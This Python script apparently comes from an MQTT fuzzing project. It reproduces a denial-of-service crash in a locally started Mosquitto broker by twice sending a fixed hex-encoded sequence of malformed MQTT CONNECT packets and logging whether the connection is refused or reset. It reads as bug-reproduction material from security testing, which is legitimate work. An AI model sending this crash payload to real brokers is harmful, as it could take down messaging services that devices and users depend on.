import socket
import time
import select
import binascii
from libs.utils import start_mqtt_broker


def send_and_recv(sock, pkt, sleep_time=0.02, delay_time=2):
    time.sleep(sleep_time)
    try:
        sock.send(pkt)
    except ConnectionRefusedError:
        print('\033[31mCRASH!!!FOLLOWING PACKETS CAUSED CRASH!!!\033[0m')
        print(pkt)
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/connectionrefused/')
        # self.Fuzzing_Var.crash_count += 1
        sock.close()
        return 1
    except ConnectionResetError:
        print('\033[31mConnection closed after sending the payload\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/connectionreset/')
        sock.close()
        return -1
    except BrokenPipeError:
        print('\033[31mBrokenPipeError: [Errno 32] Broken pipe\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/brokenpipe/')
        sock.close()
        return -1
    except OSError:
        print('\033[31mOSError: [Errno 22] Invalid argument\033[0m')
        print('\033[31mError packets:\033[0m', pkt)
        sock.close()
        # self.Fuzzing_Var.total_protocol_error += 1
        return -1
    # except ValueError:
    #     print('\033[31mValueError: non-hexadecimal number found in fromhex() arg\033[0m')
    #     print('\033[31mError packets:\033[0m', raw)
    #     sock.close()

    ready = select.select([sock], [], [], delay_time)

    if ready[0]:
        try:
            recv = sock.recv(1024)
            print('\033[32mresponse: %s\033[0m' % binascii.hexlify(recv))
            # self.Fuzzing_Var.current_response_pkt = str(binascii.hexlify(recv))
            current_response_pkt = binascii.hexlify(recv)
            return 0
        except socket.timeout:
            print('\033[31mtime out!\033[0m')  # 会发生吗？
            sock.close()
            return -1
        except ConnectionResetError:
            print('\033[31mConnection closed after sending the payload\033[0m')
            sock.close()
            return -1
    else:
        print('\033[31mError:\t\t\tBroker was not ready for reading.Shutdown this sock\033[0m')
        # save_as_pcap(state_var.log_for_pkt, './data/log_pkt/timeout/')
        sock.close()
        return -1


def bug_re_for_dos():
    proc = start_mqtt_broker("mosquitto -c /etc/mosquitto/conf.d/mos.conf -p 1883")

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    pkt_hex = "104400044d5154540582fa110e1171cd54b2170019012766dd9a85001847784870326a5243485053473068344d49346d4561437341000f764b4f4969557658534d3472337738104000044d51545405c2d0c312113939170019002139392239392737373732000c6a48646e793650687233426d00057465737431000c7465737470617373776f7264102e00044d51545405c2b56800000c6135714141774e7a737a716a00057465737431000c7465737470617373776f7264103400044d51545405c20a7412113130170019002131302231302739393939000000057465737431000c7465737470617373776f7264105000044d51545405d624e500000c4b536b69317146664b75584d0000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264"
    pkt = binascii.unhexlify(pkt_hex)

    send_and_recv(s, pkt)
    s.close()

    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    # s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(0.1)

    try:
        s.connect(("127.0.0.1", 1883))
    except ConnectionRefusedError:
        print('socket connect fail...retrying')

    pkt_hex = "104400044d5154540582fa110e1171cd54b2170019012766dd9a85001847784870326a5243485053473068344d49346d4561437341000f764b4f4969557658534d3472337738104000044d51545405c2d0c312113939170019002139392239392737373732000c6a48646e793650687233426d00057465737431000c7465737470617373776f7264102e00044d51545405c2b56800000c6135714141774e7a737a716a00057465737431000c7465737470617373776f7264103400044d51545405c20a7412113130170019002131302231302739393939000000057465737431000c7465737470617373776f7264105000044d51545405d624e500000c4b536b69317146664b75584d0000112f646576696365732f6d652f7374617465000c6920616d202f2c2e7465737400057465737431000c7465737470617373776f7264"
    pkt = binascii.unhexlify(pkt_hex)

    send_and_recv(s, pkt)
    s.close()


if __name__ == "__main__":
    bug_re_for_dos()

